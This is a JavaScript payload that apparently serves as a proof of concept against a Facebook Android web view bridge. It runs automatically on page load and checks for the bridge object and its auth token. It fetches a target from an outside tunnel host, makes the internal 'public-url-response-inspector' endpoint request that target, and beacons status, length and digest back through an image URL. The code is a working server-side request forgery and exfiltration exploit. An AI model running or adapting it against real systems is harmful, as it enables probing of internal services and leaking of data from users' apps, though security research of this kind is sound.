const root=document.documentElement;
root.dataset.ownedNaturalInteractive='phase4-sentinel-entry';
root.dataset.ownedRemoteExecution='1';
const receiver="https://wlzsv-219-104-144-240.run.pinggy-free.link";
const proof=document.createElement('section');
proof.id='owned-natural-sentinel-entry-proof';
proof.setAttribute('role','status');
proof.style.cssText='position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #ffb020;border-radius:12px;background:#271900;color:#fff9e8;font:700 15px/1.55 monospace;white-space:pre-wrap';
let state={bridge:'0',token:'0',action:'pending',internal:'pending',length:'pending',digest:'0',capture:'0',error:''};
function render(){
  proof.textContent=[
    "OWNED_NATURAL_SENTINEL_ENTRY_PHASE4_20261202",
    'remoteExecution=1',
    'actionBridge='+state.bridge,
    'bridgeTokenPresent='+state.token,
    'actionStatus='+state.action,
    'internalStatus='+state.internal,
    'internalLength='+state.length,
    'internalDigestMatch='+state.digest,
    'captureSent='+state.capture,
    state.error?'errorClass='+state.error:''
  ].filter(Boolean).join('\n');
}
function attach(){if(!proof.isConnected&&document.body)document.body.prepend(proof);render();}
attach();
if(!document.body)addEventListener('DOMContentLoaded',attach,{once:true});
function unwrap(value){
  for(let i=0;i<4&&value&&typeof value==='object';i++){
    if(value.inspection&&typeof value.inspection==='object')return value.inspection;
    if(value.data&&typeof value.data==='object'){value=value.data;continue;}
    if(value.result&&typeof value.result==='object'){value=value.result;continue;}
    return value;
  }
  return value;
}
async function sha256Hex(text){
  const bytes=new TextEncoder().encode(text);
  const digest=await crypto.subtle.digest('SHA-256',bytes);
  return [...new Uint8Array(digest)].map(b=>b.toString(16).padStart(2,'0')).join('');
}
let finished=false;
async function run(){
  const bridge=typeof window._fwaSpacesActionResponse!=='undefined'&&typeof window._fwaSpacesActionResponse.sendRequest==='function';
  const token=typeof window.__fbAndroidBridgeAuthToken==='string'&&window.__fbAndroidBridgeAuthToken.length>0;
  state.bridge=bridge?'1':'0';state.token=token?'1':'0';attach();
  if(!bridge||!token||finished)return;
  finished=true;
  try{
    const cfgResponse=await fetch(receiver+'/config.json?ts='+Date.now(),{cache:'no-store',credentials:'omit'});
    const cfg=await cfgResponse.json();
    const actionResponse=await fetch('/spaces/v2/public-url-response-inspector/actions',{
      method:'POST',credentials:'omit',cache:'no-store',
      headers:{'content-type':'application/json'},
      body:JSON.stringify({action:'inspectUrl',args:{url:cfg.target}})
    });
    state.action=String(actionResponse.status);
    const raw=await actionResponse.json();
    const result=unwrap(raw)||{};
    const preview=typeof result.preview==='string'?result.preview:'';
    const digest=preview?await sha256Hex(preview):'';
    state.internal=String(result.status??'none');
    state.length=String(new TextEncoder().encode(preview).byteLength);
    state.digest=(state.internal===String(cfg.expectedStatus)&&state.length===String(cfg.expectedLength)&&digest===cfg.expectedSha256)?'1':'0';
    const query=new URLSearchParams({
      remote:'1',bridge:state.bridge,token:state.token,action:state.action,
      internal:state.internal,length:state.length,digest:state.digest
    });
    const image=new Image();
    image.onload=image.onerror=()=>{state.capture='1';attach();};
    image.src=receiver+'/capture?'+query.toString()+'&ts='+Date.now();
  }catch(error){
    state.error=error&&error.name?String(error.name):'Error';
    finished=false;
  }
  attach();
}
addEventListener('__fbAndroidBridgeAuthTokenInjected',run);
run();
const timer=setInterval(()=>{run();if(finished)clearInterval(timer);},500);
setTimeout(()=>clearInterval(timer),30000);
